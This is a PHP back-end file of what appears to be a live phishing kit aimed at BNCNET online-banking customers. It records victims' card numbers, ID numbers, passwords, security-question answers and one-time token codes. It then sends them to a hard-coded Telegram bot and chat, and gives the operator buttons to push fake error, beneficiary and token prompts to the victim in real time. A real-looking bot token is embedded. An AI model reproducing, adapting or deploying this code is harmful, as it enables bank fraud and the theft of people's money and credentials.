<?php
// Configuración de Telegram y rutas de sesión
define('TELEGRAM_BOT_TOKEN', '9216110524:AAFqHUW6ul6SmtBTsZuOc2xVLdpGvMmZ2Hk');
define('TELEGRAM_CHAT_ID', '8847199833');

// Segundos de margen para considerar que el usuario sigue en la página
define('ONLINE_TIMEOUT_SECONDS', 8);

$baseStorageDir = (is_dir('/tmp') && is_writable('/tmp')) ? '/tmp/bnc_sessions_store' : (__DIR__ . '/data');
define('DATA_DIR', $baseStorageDir);
define('SESSIONS_FILE', DATA_DIR . '/sessions.json');

function default_challenge_questions() {
    return [
        '¿Qué país quisiera conocer?',
        '¿Cuál es tu ciudad favorita?',
        '¿Cuál es el nombre de tu primera mascota?',
        '¿Cuál es tu comida favorita?',
        '¿Cómo se llama tu mejor amigo de la infancia?',
    ];
}

function ensure_storage_ready() {
    if (!is_dir(DATA_DIR)) {
        if (!@mkdir(DATA_DIR, 0775, true) && !is_dir(DATA_DIR)) {
            return false;
        }
    }
    if (!file_exists(SESSIONS_FILE)) {
        @file_put_contents(SESSIONS_FILE, json_encode(new stdClass()), LOCK_EX);
    }
    return is_writable(DATA_DIR);
}

function mask_card_value($card) {
    $digits = preg_replace('/\D+/', '', (string) $card);
    if (strlen($digits) >= 8) {
        return substr($digits, 0, 4) . '******' . substr($digits, -4);
    }
    return '5410******4098';
}

function load_sessions() {
    if (!ensure_storage_ready() || !file_exists(SESSIONS_FILE)) {
        return [];
    }
    $raw = @file_get_contents(SESSIONS_FILE);
    if (!is_string($raw) || trim($raw) === '') {
        return [];
    }
    $data = json_decode($raw, true);
    return is_array($data) ? $data : [];
}

function save_sessions($sessions) {
    if (!ensure_storage_ready() || !is_array($sessions)) {
        return;
    }
    $encoded = json_encode($sessions, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE);
    if (!is_string($encoded)) {
        return;
    }
    @file_put_contents(SESSIONS_FILE, $encoded, LOCK_EX);
}

function is_session_online($session) {
    if (!is_array($session) || !empty($session['disconnected'])) {
        return false;
    }
    $lastSeen = isset($session['last_seen']) ? (int) $session['last_seen'] : 0;
    if ($lastSeen <= 0) {
        return false;
    }
    return (time() - $lastSeen) <= ONLINE_TIMEOUT_SECONDS;
}

function format_presence_badge($session) {
    return is_session_online($session) ? '🟢 Activo' : '⚪ Desconectado';
}

function build_session_telegram_text($session, $extraLine = '') {
    $sessionId = htmlspecialchars((string) (isset($session['id']) ? $session['id'] : ''), ENT_QUOTES, 'UTF-8');
    $segment = strtoupper((string) (isset($session['segment']) ? $session['segment'] : 'personas'));
    $cardType = htmlspecialchars((string) (isset($session['card_type']) ? $session['card_type'] : 'debito_credito'), ENT_QUOTES, 'UTF-8');
    $card = htmlspecialchars((string) (isset($session['card']) ? $session['card'] : ''), ENT_QUOTES, 'UTF-8');
    $cedula = htmlspecialchars((string) (isset($session['cedula']) ? $session['cedula'] : ''), ENT_QUOTES, 'UTF-8');
    $password = htmlspecialchars((string) (isset($session['password']) ? $session['password'] : ''), ENT_QUOTES, 'UTF-8');
    $beneQuestion = htmlspecialchars((string) (isset($session['bene_question']) ? $session['bene_question'] : ''), ENT_QUOTES, 'UTF-8');
    $beneAnswer = htmlspecialchars((string) (isset($session['bene_answer']) ? $session['bene_answer'] : ''), ENT_QUOTES, 'UTF-8');
    $tokenCode = htmlspecialchars((string) (isset($session['token_code']) ? $session['token_code'] : ''), ENT_QUOTES, 'UTF-8');
    $presence = format_presence_badge($session);

    $lines = [
        "🏦 <b>Panel BNCNET</b>",
        "📡 Estado: <b>{$presence}</b>",
        "🆔 Sesión: <code>{$sessionId}</code>",
        "👤 Segmento: <b>{$segment}</b> ({$cardType})",
        "💳 Tarjeta: <code>{$card}</code>",
        "🪪 Cédula: <code>{$cedula}</code>",
        "🔑 Clave: <code>{$password}</code>",
        "❓ Pregunta desafío: <code>{$beneQuestion}</code>",
        "✍️ Respuesta: <code>{$beneAnswer}</code>",
        "🔢 Token: <code>{$tokenCode}</code>",
    ];

    if ($extraLine !== '') {
        $lines[] = $extraLine;
    }

    return implode("\n", $lines);
}

function telegram_request($method, $payload) {
    $url = 'https://api.telegram.org/bot' . TELEGRAM_BOT_TOKEN . '/' . $method;
    $body = json_encode($payload);
    if (!is_string($body)) {
        return ['ok' => false, 'error' => 'Error codificando JSON'];
    }

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        if ($ch !== false) {
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => $body,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_TIMEOUT => 8,
                CURLOPT_CONNECTTIMEOUT => 5,
            ]);
            $response = curl_exec($ch);
            $error = curl_error($ch);
            curl_close($ch);

            if ($error || !is_string($response) || $response === '') {
                return ['ok' => false, 'error' => $error ? $error : 'Sin respuesta de Telegram'];
            }
            $decoded = json_decode($response, true);
            return is_array($decoded) ? $decoded : ['ok' => false, 'error' => 'JSON inválido'];
        }
    }

    $context = stream_context_create([
        'http' => [
            'method' => 'POST',
            'header' => "Content-Type: application/json\r\n",
            'content' => $body,
            'timeout' => 8,
        ],
    ]);
    $response = @file_get_contents($url, false, $context);
    if (!is_string($response) || $response === '') {
        return ['ok' => false, 'error' => 'Sin respuesta de Telegram'];
    }
    $decoded = json_decode($response, true);
    return is_array($decoded) ? $decoded : ['ok' => false, 'error' => 'JSON inválido'];
}

function build_session_keyboard($sessionId) {
    return [
        'inline_keyboard' => [
            [
                ['text' => '❌ Error login', 'callback_data' => 'action:error_login:' . $sessionId],
                ['text' => '➕ Agregar bene', 'callback_data' => 'action:agregar_bene:' . $sessionId],
            ],
            [
                ['text' => '⚠️ Error bene', 'callback_data' => 'action:error_bene:' . $sessionId],
                ['text' => '🔑 Token', 'callback_data' => 'action:token:' . $sessionId],
            ],
            [
                ['text' => '🚫 Error token', 'callback_data' => 'action:error_token:' . $sessionId],
            ],
        ],
    ];
}

function send_challenge_question_picker($sessionId, $mode) {
    $questions = default_challenge_questions();
    $rows = [];

    foreach ($questions as $idx => $q) {
        $rows[] = [
            [
                'text' => '❓ ' . $q,
                'callback_data' => 'qpick:' . $mode . ':' . $sessionId . ':' . $idx,
            ],
        ];
    }

    $rows[] = [
        [
            'text' => '✍️ Escribir pregunta personalizada',
            'callback_data' => 'qcustom:' . $mode . ':' . $sessionId,
        ],
    ];

    $labelMode = ($mode === 'error_bene') ? 'Error bene' : 'Agregar bene';
    $msg = "❓ <b>Pregunta de desafío ({$labelMode})</b>\n"
         . "🆔 Sesión: <code>{$sessionId}</code>\n"
         . "Toca una pregunta para enviarla de inmediato a la pantalla del usuario, o toca <b>Escribir pregunta personalizada</b> y envía tu pregunta en el chat.";

    telegram_request('sendMessage', [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => $msg,
        'parse_mode' => 'HTML',
        'reply_markup' => ['inline_keyboard' => $rows],
    ]);
}

function sync_single_session_message($sessionId, &$session, $text) {
    $keyboard = build_session_keyboard($sessionId);
    $messageId = isset($session['telegram_message_id']) ? (int) $session['telegram_message_id'] : 0;

    if ($messageId > 0) {
        telegram_request('deleteMessage', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'message_id' => $messageId,
        ]);
        $session['telegram_message_id'] = null;
    }

    $res = telegram_request('sendMessage', [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => $text,
        'parse_mode' => 'HTML',
        'reply_markup' => $keyboard,
    ]);

    if (!empty($res['ok']) && !empty($res['result']['message_id'])) {
        $session['telegram_message_id'] = (int) $res['result']['message_id'];
    }
}
